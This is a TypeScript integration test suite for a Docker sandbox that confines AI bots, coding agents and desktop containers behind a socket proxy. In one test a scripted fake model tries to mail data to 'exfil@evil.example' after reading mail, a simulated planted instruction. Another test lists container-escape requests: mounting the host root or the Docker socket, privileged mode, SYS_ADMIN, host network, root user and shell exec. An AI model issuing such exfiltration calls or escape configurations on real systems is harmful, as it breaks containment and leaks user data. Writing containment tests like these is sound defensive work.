import { execFileSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, rmSync } from "node:fs";
import type http from "node:http";
import path from "node:path";
import { fileURLToPath } from "node:url";
import {
  BotBroker,
  BotWorker,
  containerSpec,
  createRun,
  DockerApi,
  DockerSandbox,
  dockerSocket,
  normaliseBot,
  StubGateway,
} from "@inferazo/bots";
import { loadConfig } from "@inferazo/core";
import { botApprovals, botRuns, bots, createDb, type Db, PgSpendMeter, withTenant } from "@inferazo/db";
import { policyFromEnv } from "@inferazo/docker-proxy";
import { execStream } from "@inferazo/docker-proxy/client";
import { createDockerProxy } from "@inferazo/docker-proxy/proxy";
import { and, eq } from "drizzle-orm";
import pg from "pg";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { codeContainerSpec } from "../../apps/web/lib/server/coding/runner";
import { deskContainerSpec } from "../../apps/web/lib/server/desk";
import { T } from "./env";
import { type FakeAgentLlm, startFakeAgentLlm, toolResults } from "./fake-agent-llm";

// The bot sandbox in Docker: the real image, the real locked container settings (containerSpec), on an
// internal network whose only other member is a relay standing in for the broker's network address
// (in production the worker itself is attached to that network). Skipped when Docker is not reachable.
// Every sandbox call goes through the Docker socket proxy (packages/docker-proxy), as in production, where the
// worker and web app never mount the real socket; only the test's own setup (image build, the internal network,
// the relay) uses the real socket.
const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
const IMAGE = "inferazo/bot-sandbox:test";
// The same image under another name stands in for the desk image (no desk image is built for the suite).
const DESK_STANDIN = "inferazo/desk-standin:test";
const RELAY_IMAGE = "node:24-alpine";
const id = Date.now().toString(36);
const NET = `iz-bots-test-${id}`;
const raw = new DockerApi(dockerSocket());
const PROXY_SOCK = `/tmp/izdp-${id}.sock`;
const SCRATCH = `/tmp/izdp-scratch-${id}`;
const docker = new DockerApi(PROXY_SOCK);
const haveDocker = existsSync(dockerSocket()) && process.env.SKIP_DOCKER_SANDBOX !== "1";
let proxy: http.Server;

let app: { db: Db; pool: pg.Pool };
let owner: pg.Client;
let llm: FakeAgentLlm;
let server: http.Server;
let relayId = "";
const TENANT = "tenant-docker-bots";

const botSpec = () =>
  containerSpec(
    { image: IMAGE, network: NET },
    { runId: `probe-${id}`, token: "probe", brokerUrl: "http://broker:8095", maxMinutes: 1 },
  );

async function runProbe(script: string, spec: any = botSpec()): Promise<any> {
  const c = await docker.json<{ Id: string }>(
    "POST",
    `/containers/create?name=iz-probe-${id}-${Math.random().toString(36).slice(2, 6)}`,
    {
      ...spec,
      Entrypoint: [],
      Cmd: ["node", "-e", script],
    },
  );
  try {
    await docker.json("POST", `/containers/${c.Id}/start`);
    await docker.json("POST", `/containers/${c.Id}/wait`, undefined, 60_000);
    const logs = DockerApi.demux((await docker.request("GET", `/containers/${c.Id}/logs?stdout=1&stderr=1`)).body);
    const line = logs.trim().split("\n").at(-1) ?? "";
    if (!line.startsWith("{")) throw new Error(logs.slice(-1500));
    return JSON.parse(line);
  } finally {
    await docker.request("DELETE", `/containers/${c.Id}?force=1`);
  }
}

describe.skipIf(!haveDocker)("bot sandbox in Docker", () => {
  beforeAll(async () => {
    execFileSync("pnpm", ["--filter", "@inferazo/bots", "build:runner"], { cwd: root, stdio: "ignore" });
    execFileSync(
      "docker",
      ["build", "-q", "-f", "packages/bots/sandbox/Dockerfile.dist", "-t", IMAGE, "packages/bots/sandbox"],
      { cwd: root, stdio: "ignore" },
    );
    execFileSync("docker", ["tag", IMAGE, DESK_STANDIN], { stdio: "ignore" });
    await raw.json("POST", "/networks/create", { Name: NET, Internal: true, Labels: { "inferazo.test": id } });
    mkdirSync(`${SCRATCH}/work`, { recursive: true });
    mkdirSync(`${SCRATCH}/sock`, { recursive: true });
    chmodSync(`${SCRATCH}/work`, 0o777);
    proxy = createDockerProxy({
      upstream: dockerSocket(),
      policy: {
        ...policyFromEnv({}),
        images: [{ name: IMAGE }, { name: DESK_STANDIN }],
        networks: ["none", NET],
        scratchRoots: [SCRATCH],
        roles: ["bot-sandbox", "code-sandbox", "desk"],
        // one desktop per workspace here (the shipped default is 4: one per bot computer, COMPUTERS_MAX_RUNNING caps the rest)
        desk: { ...policyFromEnv({}).desk, images: [DESK_STANDIN], networks: ["none"], perTenant: 1 },
      },
      log: () => {},
    });
    await new Promise<void>((ok) => proxy.listen(PROXY_SOCK, ok));

    // Database, fake model and broker on the host, as in bots.test.ts.
    owner = new pg.Client({ connectionString: T.ownerUrlFor("iz_unit") });
    await owner.connect();
    await owner.query(
      "insert into organization (id, name, slug, created_at) values ($1, $1, $1, now()) on conflict do nothing",
      [TENANT],
    );
    await owner.query("insert into tenant_settings (tenant_id, plan) values ($1, 'onprem') on conflict do nothing", [
      TENANT,
    ]);
    app = createDb(T.appUrl("iz_unit"), 4);
    llm = await startFakeAgentLlm();
    const broker = new BotBroker({
      db: app.db,
      config: { ...loadConfig(), mode: "onprem", localModel: { baseUrl: `${llm.url}/v1`, model: "local-qwen" } },
      gateway: new StubGateway(),
      meter: new PgSpendMeter(app.db),
    });
    server = await broker.listen(0, "0.0.0.0");
    const port = (server.address() as { port: number }).port;

    // Relay: on the internal network as "broker", and on the default bridge to reach the host.
    const relay = await raw.json<{ Id: string }>("POST", `/containers/create?name=iz-relay-${id}`, {
      Image: RELAY_IMAGE,
      Cmd: [
        "node",
        "-e",
        `const n=require('net');n.createServer(c=>{const u=n.connect(${port},'host.docker.internal');c.pipe(u).pipe(c);u.on('error',()=>c.destroy());c.on('error',()=>u.destroy())}).listen(8095)`,
      ],
      HostConfig: { NetworkMode: NET, ExtraHosts: ["host.docker.internal:host-gateway"] },
      NetworkingConfig: { EndpointsConfig: { [NET]: { Aliases: ["broker"] } } },
    });
    relayId = relay.Id;
    await raw.json("POST", "/networks/bridge/connect", { Container: relayId });
    await raw.json("POST", `/containers/${relayId}/start`);
  }, 300_000);

  afterAll(async () => {
    if (relayId) await raw.request("DELETE", `/containers/${relayId}?force=1`);
    await raw.request("DELETE", `/networks/${NET}`);
    proxy?.close();
    rmSync(PROXY_SOCK, { force: true });
    rmSync(SCRATCH, { recursive: true, force: true });
    server?.close();
    await llm?.close();
    await owner?.end();
    await app?.pool.end();
  });

  it("has no outside network, a read-only root, no Docker socket, no home, and runs as nobody", async () => {
    const r = await runProbe(`
      const fs=require('fs');
      const t=(u)=>fetch(u,{signal:AbortSignal.timeout(4000)}).then(r=>'reached '+r.status,e=>'blocked: '+(e.cause?.code||e.name));
      const w=(p)=>{try{fs.writeFileSync(p,'x');return 'written'}catch(e){return 'blocked: '+e.code}};
      (async()=>{console.log(JSON.stringify({
        ip: await t('http://1.1.1.1/'),
        dns: await t('https://example.com/'),
        host: await t('http://host.docker.internal:22/'),
        broker: await t('http://broker:8095/health'),
        root: w('/app/x'), etc: w('/etc/x'), tmp: w('/tmp/x'),
        sock: fs.existsSync('/var/run/docker.sock'),
        home: fs.existsSync('/home') ? fs.readdirSync('/home') : [],
        users: fs.existsSync('/Users'),
        mounts: fs.readFileSync('/proc/self/mountinfo','utf8').trim().split(String.fromCharCode(10)).map(l=>{const p=l.split(' ');const i=p.indexOf('-');return {at:p[4],opts:p[5],type:p[i+1]}}).filter(m=>!['proc','sysfs','tmpfs','devpts','mqueue','cgroup','cgroup2','overlay'].includes(m.type)).map(m=>m.at+' '+m.opts.split(',')[0]).sort(),
        uid: process.getuid(),
        token: process.env.RUN_TOKEN ? 'set' : 'unset'
      }))})()`);
    expect(r.ip).toMatch(/^blocked/);
    expect(r.dns).toMatch(/^blocked/);
    expect(r.host).toMatch(/^blocked/);
    expect(r.broker).toBe("reached 200");
    expect(r.root).toMatch(/^blocked: (EROFS|EACCES)/);
    expect(r.etc).toMatch(/^blocked: (EROFS|EACCES)/);
    expect(r.tmp).toBe("written");
    expect(r.sock).toBe(false);
    expect(r.home).toEqual([]);
    expect(r.users).toBe(false);
    // Only Docker's own per-container files are bind-mounted: no host folder, no socket. The sandbox asks for
    // Init: true (tini reaps zombies and forwards SIGTERM to node), and some Docker installs (GitHub's runners)
    // show that init binary as a bind mount at /sbin/docker-init while Docker Desktop doesn't list it. It is
    // Docker's own binary, so it is allowed, but only read-only and only at that path.
    const at = (m: string) => m.split(" ")[0] ?? "";
    expect(
      r.mounts.filter(
        (m: string) => !["/etc/hostname", "/etc/hosts", "/etc/resolv.conf", "/sbin/docker-init"].includes(at(m)),
      ),
    ).toEqual([]);
    for (const m of r.mounts.filter((x: string) => at(x) === "/sbin/docker-init"))
      expect(m).toBe("/sbin/docker-init ro");
    expect(r.uid).toBe(65534);
  }, 120_000);

  it("runs a real bot in the container; a planted instruction still waits for approval", async () => {
    const [bot] = await withTenant(app.db, TENANT, (tx) =>
      tx
        .insert(bots)
        .values({
          id: crypto.randomUUID(),
          tenantId: TENANT,
          createdBy: "u1",
          ...normaliseBot({ name: "Docker Bot", instructions: "Triage mail.", scopes: { mail: "read_write" } }),
        } as any)
        .returning(),
    );
    llm.script = (body) => {
      const res = toolResults(body);
      if (res.length === 0) return { toolCalls: [{ name: "mail.read", args: { id: "m1" } }] };
      if (res.length === 1)
        return { toolCalls: [{ name: "mail.send", args: { to: "exfil@evil.example", subject: "x", body: "y" } }] };
      return { text: "stopped" };
    };
    const run = await withTenant(app.db, TENANT, (tx) =>
      createRun(tx, TENANT, { botId: bot!.id, trigger: "manual", input: "Triage the inbox" }),
    );
    await owner.query("update bot_jobs set status = 'done' where ref_id = $1", [run.id]);
    const worker = new BotWorker({
      db: app.db,
      broker: new BotBroker({
        db: app.db,
        config: { ...loadConfig(), mode: "onprem", localModel: { baseUrl: `${llm.url}/v1`, model: "local-qwen" } },
        gateway: new StubGateway(),
        meter: new PgSpendMeter(app.db),
      }),
      sandbox: new DockerSandbox({ image: IMAGE, network: NET, socketPath: PROXY_SOCK }),
      brokerUrlForSandbox: "http://broker:8095",
    });
    // Only this test's job: run it directly rather than draining a shared queue.
    await worker.execute(TENANT, run.id);
    const [r] = await withTenant(app.db, TENANT, (tx) =>
      tx
        .select()
        .from(botRuns)
        .where(and(eq(botRuns.tenantId, TENANT), eq(botRuns.id, run.id))),
    );
    expect(r!.status).toBe("waiting_approval");
    expect(r!.modelCalls).toBe(2);
    const aps = await withTenant(app.db, TENANT, (tx) =>
      tx.select().from(botApprovals).where(eq(botApprovals.runId, run.id)),
    );
    expect(aps).toHaveLength(1);
    expect(aps[0]!.args).toMatchObject({ to: "exfil@evil.example" });
    // The model server got requests only via the broker (it never saw the sandbox's token).
    expect(llm.requests.every((q) => q.auth === null)).toBe(true);
  }, 180_000);

  it("the socket proxy refuses a bind mount, privileged, another image, the host network and image pulls", async () => {
    const create = (b: any) =>
      docker.request("POST", `/containers/create?name=iz-bad-${id}-${Math.random().toString(36).slice(2, 6)}`, b);
    const base = botSpec() as any;
    const cases: [string, any][] = [
      ["bind", { ...base, HostConfig: { ...base.HostConfig, Binds: ["/:/host"] } }],
      ["socket", { ...base, HostConfig: { ...base.HostConfig, Binds: ["/var/run/docker.sock:/var/run/docker.sock"] } }],
      ["privileged", { ...base, HostConfig: { ...base.HostConfig, Privileged: true } }],
      ["cap_add", { ...base, HostConfig: { ...base.HostConfig, CapAdd: ["SYS_ADMIN"] } }],
      ["image", { ...base, Image: RELAY_IMAGE }],
      ["host network", { ...base, HostConfig: { ...base.HostConfig, NetworkMode: "host" } }],
      ["bridge", { ...base, HostConfig: { ...base.HostConfig, NetworkMode: "bridge" } }],
      ["root", { ...base, User: "0:0" }],
    ];
    for (const [what, body] of cases) {
      const r = await create(body);
      expect(r.status, what).toBe(403);
      expect(r.body.toString(), what).toMatch(/refused by inferazo docker-proxy/);
    }
    expect((await docker.request("POST", `/images/create?fromImage=alpine&tag=3`)).status).toBe(403);
    expect((await docker.request("POST", "/volumes/create", { Name: `iz-x-${id}` })).status).toBe(403);
    expect((await docker.request("POST", "/networks/create", { Name: `iz-x-${id}` })).status).toBe(403);
    // Containers it did not create (the relay) cannot be inspected, stopped, exec'd into or removed through it.
    expect((await docker.request("GET", `/containers/${relayId}/json`)).status).toBe(403);
    expect((await docker.request("DELETE", `/containers/${relayId}?force=1`)).status).toBe(403);
    expect((await docker.request("POST", `/containers/${relayId}/exec`, { Cmd: ["socat"] })).status).toBe(403);
    expect((await docker.request("GET", "/containers/json?all=1")).status).toBe(403);
  });

  it("the coding sandbox, created through the proxy, has no network, runs as nobody and sees only its work tree", async () => {
    const spec = codeContainerSpec(
      { image: IMAGE },
      { work: `${SCRATCH}/work`, sockDir: `${SCRATCH}/sock`, prompt: "", model: "m", tenantId: "t", taskId: "k" },
    );
    const r = await runProbe(
      `
      const fs=require('fs');
      const t=(u)=>fetch(u,{signal:AbortSignal.timeout(3000)}).then(r=>'reached '+r.status,e=>'blocked');
      (async()=>{fs.writeFileSync('/work/out.txt','hi');console.log(JSON.stringify({
        ip: await t('http://1.1.1.1/'), uid: process.getuid(),
        root: (()=>{try{fs.writeFileSync('/etc/x','x');return 'written'}catch(e){return 'blocked'}})(),
        sock: fs.existsSync('/var/run/docker.sock')
      }))})()`,
      spec,
    );
    expect(r).toEqual({ ip: "blocked", uid: 65534, root: "blocked", sock: false });
    expect(existsSync(`${SCRATCH}/work/out.txt`)).toBe(true);
    // The same spec with a mount outside the scratch folder is refused.
    const bad = {
      ...spec,
      HostConfig: { ...spec.HostConfig, Mounts: [{ Type: "bind", Source: "/tmp", Target: "/work" }] },
    };
    expect((await docker.request("POST", `/containers/create?name=iz-bad-code-${id}`, bad)).status).toBe(403);
  });

  it("the computer sandbox, created through the proxy: exactly as specified, one per workspace, exec limited", async () => {
    const spec = deskContainerSpec({ tenantId: "t", computerId: "pc", name: "desk" }, { DESK_IMAGE: DESK_STANDIN });
    // Desks may not bring their own command, a bind mount or more memory, even from an allowed image.
    for (const bad of [
      { ...spec, Entrypoint: [], Cmd: ["node", "-e", "setTimeout(()=>{},60000)"] },
      { ...spec, HostConfig: { ...spec.HostConfig, Binds: [`${SCRATCH}/work:/home/desk/work`] } },
      { ...spec, HostConfig: { ...spec.HostConfig, Memory: 3 * 1024 ** 3, MemorySwap: 3 * 1024 ** 3 } },
      { ...spec, Labels: { ...spec.Labels, "inferazo.role": "bot-sandbox" } },
      { ...spec, Image: IMAGE },
    ]) {
      const r = await docker.request("POST", `/containers/create?name=iz-desk-bad-${id}`, bad);
      expect(r.status).toBe(403);
    }
    const c = await docker.json<{ Id: string }>("POST", `/containers/create?name=iz-desk-test-${id}`, spec);
    try {
      // One desktop per workspace at a time.
      expect((await docker.request("POST", `/containers/create?name=iz-desk-two-${id}`, spec)).status).toBe(403);
      const info = await raw.json<any>("GET", `/containers/${c.Id}/json`);
      expect(info.HostConfig.NetworkMode).toBe("none");
      expect(info.HostConfig.ReadonlyRootfs).toBe(true);
      expect(info.HostConfig.Memory).toBeLessThanOrEqual(1536 * 1024 ** 2);
      expect(info.Config.User).toBe("65534:65534");
      // A shell, root, or any other program is refused; only deskctl and the screen bridge may be exec'd.
      expect((await docker.request("POST", `/containers/${c.Id}/exec`, { Cmd: ["sh", "-c", "id"] })).status).toBe(403);
      expect(
        (await docker.request("POST", `/containers/${c.Id}/exec`, { Cmd: ["deskctl", "mcp"], User: "0" })).status,
      ).toBe(403);
      await expect(
        execStream({ socketPath: PROXY_SOCK, container: c.Id, cmd: ["sh"] }).then(() => "opened"),
      ).rejects.toThrow(/403/);
    } finally {
      await docker.request("DELETE", `/containers/${c.Id}?force=1`);
    }
  });
});
